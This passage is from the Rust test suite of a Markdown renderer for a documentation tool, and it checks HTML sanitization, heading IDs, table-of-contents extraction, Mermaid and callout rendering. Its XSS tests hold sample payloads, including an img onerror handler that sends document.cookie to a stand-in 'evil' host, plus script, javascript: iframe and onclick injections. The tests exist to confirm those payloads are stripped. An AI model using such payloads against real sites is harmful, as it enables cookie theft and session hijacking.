        // The sanitizer only keeps web schemes; document pages resolve
        // `lekton://` targets with their own sanitizer settings.
        let result = render_markdown("[Doc](lekton://docs/a/b)");
        assert!(!result.contains("href="));
    }

    #[test]
    fn test_manual_anchor_target_preserved() {
        // Authors use empty anchors as in-page link targets; the id must survive
        // sanitization so `[x](#git_repo)` links resolve.
        let result = render_markdown("<a id=\"git_repo\"></a>\n\ntext");
        assert!(
            result.contains("id=\"git_repo\""),
            "anchor id must be preserved, got: {result}"
        );
    }

    #[test]
    fn test_anchor_keeps_no_dangerous_attributes() {
        // Allowing id/name on <a> must not let event handlers through.
        let result = render_markdown("<a id=\"x\" onclick=\"alert(1)\">link</a>");
        assert!(result.contains("id=\"x\""));
        assert!(
            !result.contains("onclick"),
            "onclick must be stripped: {result}"
        );
    }

    #[test]
    fn test_xss_raw_html_stripped() {
        let input =
            "safe text\n<img src=x onerror=\"fetch('//evil/'+document.cookie)\">\nmore text";
        let result = render_markdown(input);
        assert!(
            !result.contains("onerror"),
            "onerror handler must be stripped"
        );
        assert!(
            !result.contains("document.cookie"),
            "JS payload must be stripped"
        );
    }

    #[test]
    fn test_xss_script_tag_stripped() {
        let input = "text\n<script>alert('xss')</script>\nmore";
        let result = render_markdown(input);
        assert!(!result.contains("<script>"), "script tag must be stripped");
        assert!(!result.contains("alert"), "script content must be stripped");
    }

    #[test]
    fn test_xss_iframe_stripped() {
        let input = "text\n<iframe src=\"javascript:alert(1)\"></iframe>\nmore";
        let result = render_markdown(input);
        assert!(!result.contains("<iframe"), "iframe must be stripped");
    }

    #[test]
    fn test_empty_input() {
        let result = render_markdown("");
        assert_eq!(result, "");
    }

    #[test]
    fn test_multiline_document() {
        let input = r#"# Getting Started

Welcome to **Lekton**.

## Installation

```bash
cargo install lekton
```

- Fast
- Secure
- Dynamic
"#;
        let result = render_markdown(input);
        assert!(result.contains("<h1 id=\"getting-started\">Getting Started</h1>"));
        assert!(result.contains("<h2 id=\"installation\">Installation</h2>"));
        assert!(result.contains("<strong>Lekton</strong>"));
        assert!(result.contains("<li>Fast</li>"));
    }

    #[test]
    fn test_heading_ids_added() {
        let input = "## Hello World\n\n### Using Code";
        let result = render_markdown(input);
        assert!(result.contains("<h2 id=\"hello-world\">Hello World</h2>"));
        assert!(result.contains("<h3 id=\"using-code\">Using Code</h3>"));
    }

    #[test]
    fn test_extract_headings_basic() {
        let input = r#"# Main Title

## Section One

Some content here.

## Section Two

### Subsection 2.1

More content.

### Subsection 2.2

Even more content.

## Section Three
"#;
        let headings = extract_headings(&render_markdown(input));

        assert_eq!(headings.len(), 5);
        assert_eq!(headings[0].text, "Section One");
        assert_eq!(headings[0].level, 2);
        assert_eq!(headings[0].id, "section-one");

        assert_eq!(headings[1].text, "Section Two");
        assert_eq!(headings[1].level, 2);

        assert_eq!(headings[2].text, "Subsection 2.1");
        assert_eq!(headings[2].level, 3);
        assert_eq!(headings[2].id, "subsection-2-1");

        assert_eq!(headings[3].text, "Subsection 2.2");
        assert_eq!(headings[3].level, 3);
    }

    #[test]
    fn test_extract_headings_with_code() {
        let input = "## Using `cargo run`\n\n### The `main` function";
        let headings = extract_headings(&render_markdown(input));

        assert_eq!(headings.len(), 2);
        assert_eq!(headings[0].text, "Using cargo run");
        assert_eq!(headings[1].text, "The main function");
    }

    #[test]
    fn test_extract_headings_empty() {
        let input = "Just some text without any headings.";
        let headings = extract_headings(&render_markdown(input));
        assert_eq!(headings.len(), 0);
    }

    #[test]
    fn test_extract_headings_h1_excluded() {
        let input = "# Title\n\n## Subtitle";
        let headings = extract_headings(&render_markdown(input));

        // H1 should be excluded from TOC
        assert_eq!(headings.len(), 1);
        assert_eq!(headings[0].text, "Subtitle");
        assert_eq!(headings[0].level, 2);
    }

    #[test]
    fn table_of_contents_links_to_the_ids_of_the_page() {
        let html = render_markdown(
            "## Build & deploy\n\n## Flux {#_flux}\n\n## Literal `&lt;`\n\n##\n\n<h3>Raw</h3>",
        );
        let headings = extract_headings(&html);
        let entries: Vec<_> = headings.iter().map(|h| (&*h.text, h.level)).collect();
        assert_eq!(
            entries,
            [
                ("Build & deploy", 2),
                ("Flux", 2),
                ("Literal &lt;", 2),
                ("Raw", 3)
            ]
        );
        for heading in headings {
            assert!(html.contains(&format!("id=\"{}\"", heading.id)));
        }
    }

    #[test]
    fn a_body_saved_by_the_visual_editor_is_not_read_as_markdown() {
        // One line of HTML, except inside code.
        let html = render_markdown(
            "<h2>Setup</h2><pre><code>one\n\n    # two\n* three *</code></pre><p>1 * 2 * 3</p><h2>After</h2>",
        );
        assert_eq!(
            html,
            "<h2 id=\"setup\">Setup</h2><pre><code>one\n\n    # two\n* three *</code></pre><p>1 * 2 * 3</p><h2 id=\"after\">After</h2>"
        );
        assert_eq!(extract_headings(&html).len(), 2);
    }

    #[test]
    fn a_body_saved_from_the_rendered_page_reads_the_same() {
        // The editor used to store this when only the title was changed.
        let html = render_markdown(
            "# Title\n\nWrapped\nline.\n\n```bash\necho \"one\"\n\necho two\n```\n\n```mermaid\ngraph TD\n\nA --> B\n```\n\n| a |\n|---|\n| 1 |\n\n## After",
        );
        assert!(
            html.contains("hl-"),
            "the sample must have highlighted code"
        );
        assert_eq!(render_markdown(&html), html);
        // The sanitizer leaves an empty line where it removes a comment.
        let html = html.replace("<h2", "\n\n<h2");
        assert_eq!(render_markdown(&html), html);
    }

    #[test]
    fn the_visual_editor_gets_what_tiptap_does_not_join() {
        let markdown =
            "**The**\n[guide](lekton://docs/guide)\n\n<!-- to do -->\n\n```bash\necho \"one\"\necho \"two\"\n```";
        let words = "<p><strong>The</strong> <a href=\"lekton://docs/guide\"";
        let code = "<pre><code class=\"language-bash\">echo \"one\"\necho \"two\"</code></pre>";
        let html = render_for_editor(markdown);
        assert!(html.starts_with(words) && html.contains(code), "{html}");
        assert!(html.contains("<!-- to do -->"));
        // A page once saved as rendered, highlighting included, opens the same.
        let saved = html
            .replace("</strong> ", "</strong>\n")
            .replace(code, &render_markdown(code));
        assert!(saved.contains("<span class=\"hl-"));
        assert_eq!(render_for_editor(&saved), html);
    }

    #[test]
    fn markdown_that_starts_with_html_is_still_markdown() {
        for markdown in [
            "<https://example.com>",
            "<b>Note</b>: **bold** <i>x</i>",
            "<div align=\"center\">Logo</div>\n\n**bold**",
            "<div align=\"center\">Logo</div>\r\n\r\n**bold**",
            "<pre>code</pre>\n**bold**",
            "<img src=\"/logo.png\">\n**bold**",
            "<img src=\"/logo.png\"> **bold**",
        ] {
            assert!(!is_html_body(markdown), "{markdown:?}");
        }
        assert!(!is_html_body(""));
    }

    #[test]
    fn test_mermaid_block_rendered_as_pre() {
        let input = "```mermaid\ngraph TD\nA --> B\n```";
        let result = render_markdown(input);
        assert!(result.contains("<pre class=\"mermaid\">"));
        assert!(result.contains("graph TD"));
        assert!(!result.contains("<code"));
    }

    #[test]
    fn test_mermaid_html_escaped() {
        let input = "```mermaid\ngraph TD\nA[\"<node>\"] --> B\n```";
        let result = render_markdown(input);
        assert!(result.contains("&lt;node&gt;"));
        assert!(!result.contains("<node>"));
    }

    #[test]
    fn test_non_mermaid_code_block_unchanged() {
        let input = "```rust\nfn main() {}\n```";
        let result = render_markdown(input);
        assert!(result.contains("<code"));
        assert!(!result.contains("class=\"mermaid\""));
    }

    #[test]
    fn test_code_block_indentation_preserved() {
        let input = "```python\ndef foo():\n    x = 1\n    return x\n```";
        let result = render_markdown(input);
        // syntect wraps tokens in spans; indentation is bare text between spans,
        // so "    x" won't be contiguous — check the spaces and token separately
        assert!(
            result.contains("\n    "),
            "4-space indent newlines must be present"
        );
        assert!(result.contains("return") && result.contains("x"));
    }

    #[test]
    fn test_code_block_no_extra_newlines() {
        // Reproduces the bug where syntect splits single-line use statements
        // with braces across multiple lines.
        let code = concat!(
            "use coral::application::builder::CoralAppBuilder;\n",
            "use coral::http::application::{CoralHttpAppBuilder, ServiceConfig};\n",
            "async fn main() -> anyhow::Result<()> {\n",
            "    let startup: UsvcStartupData<CoralConfig> = load_startup_data!(?;\n",
            "    let app = CoralAppBuilder {\n",
            "        http: CoralHttpAppBuilder::default()\n",
            "            .with_configurator(|_cfg: &mut ServiceConfig| { /* services */ }),\n",
            "    };\n",
            "}\n",
        );
        let input = format!("```rust\n{code}```");
        let result = render_markdown(&input);
        println!("LONG OUTPUT:\n{result}");
        // Each use statement must stay on one line
        assert!(
            !result.contains("::\n"),
            "found unexpected newline after `::` — brace group is being split"
        );
        // The closure body must stay on one line
        assert!(
            result.contains("services"),
            "comment content must be preserved"
        );
    }

    #[test]
    fn test_callout_note() {
        let input = "> [!NOTE]\n> Useful information.";
        let result = render_markdown(input);
        assert!(result.contains("markdown-alert-note"), "got: {result}");
        assert!(result.contains("callout-title"), "got: {result}");
        assert!(result.contains("Note"), "got: {result}");
        assert!(result.contains("Useful information"), "got: {result}");
    }

    #[test]
    fn test_callout_all_types() {
        for (kind, class, title) in [
            ("NOTE", "markdown-alert-note", "Note"),
            ("TIP", "markdown-alert-tip", "Tip"),
            ("IMPORTANT", "markdown-alert-important", "Important"),
            ("WARNING", "markdown-alert-warning", "Warning"),
            ("CAUTION", "markdown-alert-caution", "Caution"),
        ] {
            let input = format!("> [!{kind}]\n> Content.");
            let result = render_markdown(&input);
            assert!(
                result.contains(class),
                "{kind}: expected class {class}, got: {result}"
            );
            assert!(
                result.contains(title),
                "{kind}: expected title {title}, got: {result}"
            );
        }
    }

    #[test]
    fn test_regular_blockquote_unaffected() {
        let result = render_markdown("> just a regular quote");
        assert!(result.contains("<blockquote>"), "got: {result}");
        assert!(!result.contains("markdown-alert"), "got: {result}");
    }

    #[test]
    fn test_slugify() {
        assert_eq!(slugify("Hello World"), "hello-world");
        assert_eq!(slugify("API Reference"), "api-reference");
        assert_eq!(slugify("Getting Started!"), "getting-started");
        assert_eq!(slugify("Using `cargo`"), "using-cargo");
        assert_eq!(slugify("Section 2.1"), "section-2-1");
    }
}
